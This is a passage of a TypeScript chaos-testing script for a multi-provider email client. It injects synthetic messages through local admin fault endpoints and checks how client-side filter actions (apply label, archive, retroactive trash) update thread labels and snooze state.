 * (Gmail, IMAP, Proton, MS Graph, EWS).
 *
 * Targets `src/services/filters/filterEngine.ts` (`computeFilterActions`,
 * `applyFiltersToMessages`, `applyFilterActionsToThreads`) bypassing high-level
 * action primitives (`archiveThread`, `trashThread`, Exchange folder-move semantics):
 *  - Part 1 (MSGraph & EWS): Incoming `{ applyLabel: customFolderId }` (without `archive`)
 *    moves the message out of Inbox into the custom folder on Exchange while leaving
 *    `INBOX`/`FOCUSED` in SQLite `thread_labels` (ghost Inbox thread + silent remote NO-OP
 *    on subsequent Archive).
 *  - Part 2 (IMAP & Proton): Incoming & live UI retroactive `{ archive: true }` calls
 *    `removeThreadLabel("INBOX")` -> `imapSmtpProvider.removeLabel("INBOX")`, stripping
 *    `INBOX` without adding `'archive'` (orphaning threads from `'archive'` and pushing
 *    empty `personalLabels: []` on read emails).
 *  - Part 3 (All 5 providers): Live UI retroactive `{ trash: true }` on a snoozed thread
 *    (+ custom-folder thread on Exchange) calls `addThreadLabel("TRASH")` instead of
 *    `trashThread()`, failing to clear `SNOOZED` / `is_snoozed` / `snooze_until` across
 *    all 5 providers and failing to remove source `customFolderLabelId` on Exchange.
 */
async function runWave118UiClientFilterActionFidelity(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 118: Client-Side Filter Action Fidelity (Exchange ApplyLabel, IMAP Archive, Retro Trash) ===");
  const ep = manifest.endpoints;
  const providerKinds = ["msgraph", "ews", "imap", "proton", "gmail"] as const;
  const ts = Date.now();
  const short = String(ts).slice(-5);

  const makeRaw = (from: string, to: string, subject: string, messageId: string, body: string): string =>
    [
      `From: ${from}`,
      `To: ${to}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: ${messageId}`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      body,
    ].join("\r\n");

  const targets: Array<{
    accountId: string;
    providerKind: (typeof providerKinds)[number];
    email: string;
    customFolderName: string;
    customFolderServerId: string;
    applyOnlyToken: string;
    applyOnlySubject: string;
    archiveIncomingToken: string;
    archiveIncomingSubject: string;
    archiveExistingToken: string;
    archiveExistingReadSubject: string;
    retroTrashToken: string;
    snoozedTrashSubject: string;
    folderTrashSubject: string;
  }> = [];

  // Phase 1: Create Exchange custom folders & inject existing messages (snoozedTrash, folderTrash, archiveExistingRead)
  for (const kind of providerKinds) {
    const mb = manifest.mailboxes.find((m) => m.providerKind === kind);
    if (!mb) continue;

    const customFolderName = kind === "msgraph" || kind === "ews" ? `W118Projects${kind}${short}` : "";
    const applyOnlyToken = `W118APPLY${kind.toUpperCase()}${short}`;
    const applyOnlySubject =
      kind === "msgraph" || kind === "ews" ? `[Wave118 ApplyLabel ${applyOnlyToken}]` : "";
    const archiveIncomingToken = `W118ARCINC${kind.toUpperCase()}${short}`;
    const archiveIncomingSubject =
      kind === "imap" || kind === "proton" ? `[Wave118 ArchiveIncoming ${archiveIncomingToken}]` : "";
    const archiveExistingToken = `W118ARCEX${kind.toUpperCase()}${short}`;
    const archiveExistingReadSubject =
      kind === "imap" || kind === "proton" ? `[Wave118 ArchiveExistingRead ${archiveExistingToken}]` : "";
    const retroTrashToken = `W118RTRASH${kind.toUpperCase()}${short}`;
    const snoozedTrashSubject = `[Wave118 SnoozedTrash ${retroTrashToken}]`;
    const folderTrashSubject =
      kind === "msgraph" || kind === "ews" ? `[Wave118 FolderTrash ${retroTrashToken}]` : "";

    let customFolderServerId = "";

    await safeAttack("wave118-phase1", mb.accountId, `${kind}-setup-phase1`, async () => {
      const rawSnoozedTrash = makeRaw(
        `Wave118 Snooze Sender <w118-snooze-${kind}-${ts}@example.test>`,
        mb.email,
        snoozedTrashSubject,
        `<w118-snooze-${kind}-${ts}@example.test>`,
        `Wave 118 snoozed thread targeted by live UI retroactive trash filter (${retroTrashToken}).`,
      );
      const rawFolderTrash = folderTrashSubject
        ? makeRaw(
            `Wave118 Folder Sender <w118-folder-${kind}-${ts}@example.test>`,
            mb.email,
            folderTrashSubject,
            `<w118-folder-${kind}-${ts}@example.test>`,
            `Wave 118 Exchange custom-folder thread targeted by live UI retroactive trash filter (${retroTrashToken}).`,
          )
        : "";
      const rawArchiveExistingRead = archiveExistingReadSubject
        ? makeRaw(
            `Wave118 Read Archive Sender <w118-arcex-${kind}-${ts}@example.test>`,
            mb.email,
            archiveExistingReadSubject,
            `<w118-arcex-${kind}-${ts}@example.test>`,
            `Wave 118 existing read email targeted by live UI retroactive archive filter (${archiveExistingToken}).`,
          )
        : "";

      const res = await adminFaultJson<{ ok: boolean; customFolderServerId?: string; error?: string }>(
        ep.adminUrl,
        "/fault/setup-wave118-phase1",
        {
          providerKind: kind,
          email: mb.email,
          customFolderName,
          rawSnoozedTrashBase64: Buffer.from(rawSnoozedTrash, "utf8").toString("base64"),
          ...(rawFolderTrash
            ? { rawFolderTrashBase64: Buffer.from(rawFolderTrash, "utf8").toString("base64") }
            : {}),
          ...(rawArchiveExistingRead
            ? { rawArchiveExistingReadBase64: Buffer.from(rawArchiveExistingRead, "utf8").toString("base64") }
            : {}),
        },
      );
      if (!res.ok) throw new Error(`wave118 phase1 setup failed for ${kind}: ${res.error ?? "unknown"}`);
      customFolderServerId = res.customFolderServerId ?? "";
      return `customFolder=${customFolderName || "n/a"}(${customFolderServerId || "n/a"})`;
    });

    targets.push({
      accountId: mb.accountId,
      providerKind: kind,
      email: mb.email,
      customFolderName,
      customFolderServerId,
      applyOnlyToken,
      applyOnlySubject,
      archiveIncomingToken,
      archiveIncomingSubject,
      archiveExistingToken,
      archiveExistingReadSubject,
      retroTrashToken,
      snoozedTrashSubject,
      folderTrashSubject,
    });
  }

  if (targets.length === 0) return;

  // Sync #1: Discover Exchange custom folders in SQLite `labels` table + ingest Phase 1 messages
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_500));

  // Phase 2: Install incoming filter rules & inject incoming messages (MSGraph/EWS applyLabel; IMAP/Proton archive)
  for (const t of targets) {
    if (t.providerKind !== "msgraph" && t.providerKind !== "ews" && t.providerKind !== "imap" && t.providerKind !== "proton") {
      continue;
    }
    await safeAttack("wave118-phase2", t.accountId, `${t.providerKind}-install-incoming-filter`, async () => {
      const isExchange = t.providerKind === "msgraph" || t.providerKind === "ews";
      const matchToken = isExchange ? t.applyOnlyToken : t.archiveIncomingToken;
      const incomingSubject = isExchange ? t.applyOnlySubject : t.archiveIncomingSubject;
      const rawIncoming = makeRaw(
        `Wave118 Incoming Sender <w118-inc-${t.providerKind}-${ts}@example.test>`,
        t.email,
        incomingSubject,
        `<w118-inc-${t.providerKind}-${ts}@example.test>`,
        `Wave 118 incoming filter test email (${matchToken}).`,
      );
      const res = await adminFaultJson<{ ok: boolean; customFolderLabelId?: string | null; error?: string }>(
        ep.adminUrl,
        "/fault/setup-wave118-phase2",
        {
          providerKind: t.providerKind,
          accountId: t.accountId,
          email: t.email,
          customFolderName: t.customFolderName,
          customFolderServerId: t.customFolderServerId,
          snoozedTrashSubject: t.snoozedTrashSubject,
          filterId: `wave118-inc-filter-${t.accountId}-${ts}`,
          filterName: isExchange
            ? `Wave118 Exchange ApplyLabel (${t.providerKind})`
            : `Wave118 IMAP Archive (${t.providerKind})`,
          matchToken,
          rawIncomingBase64: Buffer.from(rawIncoming, "utf8").toString("base64"),
        },
      );
      if (!res.ok) throw new Error(`wave118 phase2 setup failed for ${t.providerKind}: ${res.error ?? "unknown"}`);
      return `installed incoming filter (label=${res.customFolderLabelId ?? "archive"})`;
    });
  }

  // Sync #2 (SINGLE sync): Ingest incoming messages and fire incoming client-side filters
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 5_000));

  // Execute live UI + SQLite audit across all 5 providers
  await safeAttack(
    "wave118-filter-fidelity",
    targets.map((t) => t.accountId).join("+"),
    "ui-wave118-filter-fidelity",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        cases: Array<{
          providerKind: string;
          applyOnlyVisibleInInboxUi: boolean;
          applyOnlyLabelsBeforeArchive: string[];
          archiveIncomingLabels: string[];
          archiveExistingReadLabels: string[];
          snoozedTrashLabelsAfter: string[];
          snoozedTrashIsSnoozedAfter: number | null;
          snoozedTrashStillVisibleInSnoozedUi: boolean;
          folderTrashLabelsAfter: string[];
          caseError?: string | null;
        }>;
      }>(ep.adminUrl, "/fault/ui-wave118-filter-fidelity", {
        targets: targets.map((t) => ({
          accountId: t.accountId,
          providerKind: t.providerKind,
          email: t.email,
          customFolderName: t.customFolderName,
          customFolderServerId: t.customFolderServerId,
          applyOnlySubject: t.applyOnlySubject,
          archiveIncomingSubject: t.archiveIncomingSubject,
          archiveExistingToken: t.archiveExistingToken,
          archiveExistingReadSubject: t.archiveExistingReadSubject,
          retroTrashToken: t.retroTrashToken,
          snoozedTrashSubject: t.snoozedTrashSubject,
          folderTrashSubject: t.folderTrashSubject,
        })),
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave118-filter-fidelity", uiRes);

      const summary = (uiRes.cases ?? [])
        .map(
          (c) =>
            `${c.providerKind}(p1Ghost:${c.applyOnlyVisibleInInboxUi}/${JSON.stringify(c.applyOnlyLabelsBeforeArchive)},p2Inc:${JSON.stringify(c.archiveIncomingLabels)},p2Read:${JSON.stringify(c.archiveExistingReadLabels)},p3Snz:${c.snoozedTrashIsSnoozedAfter}/${c.snoozedTrashStillVisibleInSnoozedUi}/${JSON.stringify(c.snoozedTrashLabelsAfter)},p3Fld:${JSON.stringify(c.folderTrashLabelsAfter)}${c.caseError ? `,err=${c.caseError}` : ""})`,
        )
        .join(" ");
      console.log(`      [wave118-detail] ${summary}`);
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary}`;
    },
  );
}

async function main(): Promise<void> {


  const { manifestPath, durationSec, waves } = parseArgs();
  const manifest = JSON.parse(fs.readFileSync(manifestPath, "utf8")) as ChaosManifest;
  const startMs = Date.now();

  const waveList: Array<{ num: number; fn: (m: ChaosManifest) => Promise<void>; pauseMs: number }> = [
    { num: 1, fn: runWave1CursorInvalidation, pauseMs: 3000 },
    { num: 2, fn: runWave2MidSyncMutations, pauseMs: 3000 },
    { num: 3, fn: runWave3PathologicalMime, pauseMs: 3000 },
    { num: 4, fn: runWave4NetworkAndRateLimits, pauseMs: 3000 },
    { num: 5, fn: runWave5CrossMailboxBurst, pauseMs: 2000 },
    { num: 6, fn: runWave6NewFolderDelivery, pauseMs: 2000 },
    { num: 7, fn: runWave7ExpungeWithoutCursorReset, pauseMs: 2000 },
    { num: 8, fn: runWave8ServerSideFlagMutations, pauseMs: 2000 },
    { num: 9, fn: runWave9ServerSideFolderDeletion, pauseMs: 2000 },
    { num: 10, fn: runWave10ServerSideMessageMove, pauseMs: 2000 },
    { num: 11, fn: runWave11ServerSideFolderRename, pauseMs: 2000 },
    { num: 12, fn: runWave12ExchangeCategoryAndFocusedDelta, pauseMs: 2000 },
    { num: 13, fn: runWave13PartialThreadExpunge, pauseMs: 2000 },
    { num: 14, fn: runWave14AttachmentPreservationOnReply, pauseMs: 2000 },
    { num: 15, fn: runWave15CrossFolderSameDeltaThread, pauseMs: 2000 },
    { num: 16, fn: runWave16SpamTrashLifecycle, pauseMs: 2000 },
    { num: 17, fn: runWave17MultiMessageFlagTransitions, pauseMs: 2000 },
    { num: 18, fn: runWave18DraftLifecycle, pauseMs: 2000 },
    { num: 19, fn: runWave19CrossDeltaThreadingAndLateRoot, pauseMs: 2000 },
    { num: 20, fn: runWave20PartialFolderDeleteRecompute, pauseMs: 1500 },
    { num: 21, fn: runWave21LiveRendererSecurity, pauseMs: 1500 },
    { num: 22, fn: runWave22PartialThreadCategoryAndFocusedRemoval, pauseMs: 1500 },
    { num: 23, fn: runWave23SidecarSpoofAndInboxBlackhole, pauseMs: 1500 },
    { num: 24, fn: runWave24LiveSearchFtsResilience, pauseMs: 1500 },
    { num: 25, fn: runWave25NestedSpecialNameSubfolderCollision, pauseMs: 1500 },
    { num: 26, fn: runWave26MultiFolderMessageCopy, pauseMs: 1500 },
    { num: 27, fn: runWave27MultiFolderCopyLifecycle, pauseMs: 1500 },
    { num: 28, fn: runWave28MultiFolderDeleteAndUidValidityReset, pauseMs: 1500 },
    { num: 29, fn: runWave29HistoricalCursorResetPreservation, pauseMs: 1500 },
    { num: 30, fn: runWave30LateRootReparentLabelPreservation, pauseMs: 1500 },
    { num: 31, fn: runWave31ClientSideFilterExecution, pauseMs: 1500 },
    { num: 32, fn: runWave32ClientSideFilterRouting, pauseMs: 1500 },
    { num: 33, fn: runWave33NonInboxTrash, pauseMs: 1500 },
    { num: 34, fn: runWave34PermanentDeleteFromTrash, pauseMs: 1500 },
    { num: 35, fn: runWave35UiComposeAndSend, pauseMs: 1500 },
    { num: 36, fn: runWave36UiMoveToFolder, pauseMs: 1500 },
    { num: 37, fn: runWave37UiDraftDelete, pauseMs: 1500 },
    { num: 38, fn: runWave38UiUnsubscribeSecurityAndMailto, pauseMs: 1500 },
    { num: 39, fn: runWave39ReplyHeaderInjectionAndQuoteBeaconLeak, pauseMs: 1500 },
    { num: 40, fn: runWave40InlineCidSecurityAndRendering, pauseMs: 1500 },
    { num: 41, fn: runWave41UiForwardAttachmentPreservation, pauseMs: 1500 },
    { num: 42, fn: runWave42UiSnoozeSyncPersistence, pauseMs: 1500 },
    { num: 43, fn: runWave43UiScheduledSend, pauseMs: 1500 },
    { num: 44, fn: runWave44UiDraftResumeLifecycle, pauseMs: 1500 },
    { num: 45, fn: runWave45UiSpamLifecycle, pauseMs: 1500 },
    { num: 46, fn: runWave46UiQuickStepSnooze, pauseMs: 1500 },
    { num: 47, fn: runWave47UiLabelLifecycle, pauseMs: 1500 },
    { num: 48, fn: runWave48UiMuteThreadPersistence, pauseMs: 1500 },
    { num: 49, fn: runWave49UiCalendarInviteRsvpSecurity, pauseMs: 1500 },
    { num: 50, fn: runWave50UiReplyAllQuotedComma, pauseMs: 1500 },
    { num: 51, fn: runWave51UiPinAndReparentStatePersistence, pauseMs: 1500 },
    { num: 52, fn: runWave52UiViewSourceUtf8Fidelity, pauseMs: 1500 },
    { num: 53, fn: runWave53UiUndoArchiveAndTrash, pauseMs: 1500 },
    { num: 54, fn: runWave54UiContextMenuReplyBeaconAndFromInjection, pauseMs: 1500 },
    { num: 55, fn: runWave55UiReplyDraftDeletePreservesInbox, pauseMs: 1500 },
    { num: 56, fn: runWave56UiEmptyTrashPreservesInbox, pauseMs: 1500 },
    { num: 57, fn: runWave57UiPrintBeaconLeakAndIframeIsolation, pauseMs: 1500 },
    { num: 58, fn: runWave58UiQuotedCssEntityBeaconBypass, pauseMs: 1500 },
    { num: 59, fn: runWave59UiReplyThreadingHeaders, pauseMs: 1500 },
    { num: 60, fn: runWave60UiInlineForward, pauseMs: 1500 },
    { num: 61, fn: runWave61UiUnifiedMoveAndExchangeFolderMove, pauseMs: 1500 },
    { num: 62, fn: runWave62UiUnifiedContextMenuForward, pauseMs: 1500 },
    { num: 63, fn: runWave63UiUnifiedComposerSigTemplateLeak, pauseMs: 1500 },
    { num: 64, fn: runWave64UiUnifiedCommandPaletteSpam, pauseMs: 1500 },
    { num: 65, fn: runWave65UiActionBarPermanentDeletePreservesInbox, pauseMs: 1500 },
    { num: 66, fn: runWave66UiQuotedWhitespaceBeaconBypass, pauseMs: 1500 },
    { num: 67, fn: runWave67UiUnifiedUndoTrash, pauseMs: 1500 },
    { num: 68, fn: runWave68UiUnifiedTrashLeak, pauseMs: 1500 },
    { num: 69, fn: runWave69UiUnifiedSnoozePin, pauseMs: 1500 },
    { num: 70, fn: runWave70UiQuotedCssParenEscBeaconBypass, pauseMs: 1500 },
    { num: 71, fn: runWave71UiAttachmentLibrarySpamTrashLeak, pauseMs: 1500 },
    { num: 72, fn: runWave72UiAttachmentMoveRekey, pauseMs: 1500 },
    { num: 73, fn: runWave73UiSmartFolderTrashSpamLeak, pauseMs: 1500 },
    { num: 74, fn: runWave74UiUnifiedComposerAvailabilityLeak, pauseMs: 1500 },
    { num: 75, fn: runWave75UiContactSidebarLeak, pauseMs: 1500 },
    { num: 76, fn: runWave76UiTasksAccountScope, pauseMs: 1500 },
    { num: 77, fn: runWave77UiSearchBulkSelectHiddenDataLoss, pauseMs: 1500 },
    { num: 78, fn: runWave78UiSettingsPeopleAndAutocompleteLeak, pauseMs: 1500 },
    { num: 79, fn: runWave79UiReplyDraftFollowupDataLoss, pauseMs: 1500 },
    { num: 80, fn: runWave80UiScheduledSendUndoAndReplyFidelity, pauseMs: 1500 },
    { num: 81, fn: runWave81UiInlineReplyUndoSendDataLoss, pauseMs: 1500 },
    { num: 82, fn: runWave82UiAttrGtBeaconAndPixelBypass, pauseMs: 1500 },
    { num: 83, fn: runWave83UiFilterPreviewAndRetroactiveTrashSpamLeak, pauseMs: 1500 },
    { num: 84, fn: runWave84UiMoveToFolderCreateLabelAndImapGhost, pauseMs: 1500 },
    { num: 85, fn: runWave85UiCrossAccountContactAndTemplateExpansion, pauseMs: 1500 },
    { num: 86, fn: runWave86UiModalShortcutBleedthrough, pauseMs: 1500 },
    { num: 87, fn: runWave87UiAccountListLeakAndDuplicateRows, pauseMs: 1500 },
    { num: 88, fn: runWave88UiSnoozedActionCorruption, pauseMs: 1500 },
    { num: 89, fn: runWave89UiNonMailShortcutBleedthrough, pauseMs: 1500 },
    { num: 90, fn: runWave90UiCategoryAndBadgeTrashLeak, pauseMs: 1500 },
    { num: 91, fn: runWave91UiSnoozedMoveToFolderAndStarredBadgeDrift, pauseMs: 1500 },
    { num: 92, fn: runWave92UiDndSidebarCorruption, pauseMs: 1500 },
    { num: 93, fn: runWave93UiBundledInboxCorruption, pauseMs: 1500 },
    { num: 94, fn: runWave94UiOpenedUnreadZombieAndDraftBadgeLeak, pauseMs: 1500 },
    { num: 95, fn: runWave95UiDraftBadgeLiveDesync, pauseMs: 1500 },
    { num: 96, fn: runWave96UiStaleReadingPaneToggleCorruption, pauseMs: 1500 },
    { num: 97, fn: runWave97UiTrashSpamArchiveMutualExclusion, pauseMs: 1500 },
    { num: 98, fn: runWave98UiTrashSpamSnoozeCorruption, pauseMs: 1500 },
    { num: 99, fn: runWave99UiNonInboxUndoInboxInjection, pauseMs: 1500 },
    { num: 100, fn: runWave100UiSnoozeUndoAndSpamMuteCorruption, pauseMs: 1500 },
    { num: 101, fn: runWave101ElectronFsIpcPathTraversal, pauseMs: 1500 },
    { num: 102, fn: runWave102UiDndSnoozeAndEwsFolderCorruption, pauseMs: 1500 },
    { num: 103, fn: runWave103UiExchangeArchivedTrashUndo, pauseMs: 1500 },
    { num: 104, fn: runWave104UiExchangeDndArchiveHijack, pauseMs: 1500 },
    { num: 105, fn: runWave105UiSpamTrashUnsubscribeArchiveHijack, pauseMs: 1500 },
    { num: 106, fn: runWave106UiExchangeCustomFolderTrashUndo, pauseMs: 0 },
    { num: 107, fn: runWave107ConcurrentThreadMutations, pauseMs: 2000 },
    { num: 108, fn: runWave108CalendarConcurrency, pauseMs: 2000 },
    { num: 109, fn: runWave109SearchSettingsAttachmentConcurrency, pauseMs: 2000 },
    { num: 110, fn: runWave110UiExchangeTrashSpamArchiveNoop, pauseMs: 0 },
    { num: 111, fn: runWave111UiOfflineUndoZombieQueue, pauseMs: 0 },
    { num: 112, fn: runWave112UiOfflineGmailBatchModifyCorruption, pauseMs: 0 },
    { num: 113, fn: runWave113UiExchangeRepliedThreadUndoSentHijack, pauseMs: 0 },
    { num: 114, fn: runWave114UiDateFilterSearchAndSmartFolder, pauseMs: 0 },
    { num: 115, fn: runWave115UiCustomFolderMoveGhostLabels, pauseMs: 0 },
    { num: 116, fn: runWave116UiDraftResumeAttachmentAndThreadingFidelity, pauseMs: 0 },
    { num: 117, fn: runWave117UiResumedDraftCleanupAndSchedUndo, pauseMs: 0 },
    { num: 118, fn: runWave118UiClientFilterActionFidelity, pauseMs: 0 },
  ];

  const selected = waves ? waveList.filter((w) => waves.has(w.num)) : waveList;
  for (let i = 0; i < selected.length; i++) {
    const wave = selected[i]!;
    await wave.fn(manifest);
    if (i < selected.length - 1 && wave.pauseMs > 0) {
      await new Promise((r) => setTimeout(r, wave.pauseMs));
    }
  }

  // Optional soak/fuzz loop when --duration is provided
  while (durationSec > 0 && Date.now() - startMs < durationSec * 1000) {
    await runWave2MidSyncMutations(manifest);
    await new Promise((r) => setTimeout(r, 3000));
  }
}

main().catch((err) => {
  console.error("[chaos-attacker] fatal:", err);
  process.exit(1);
});
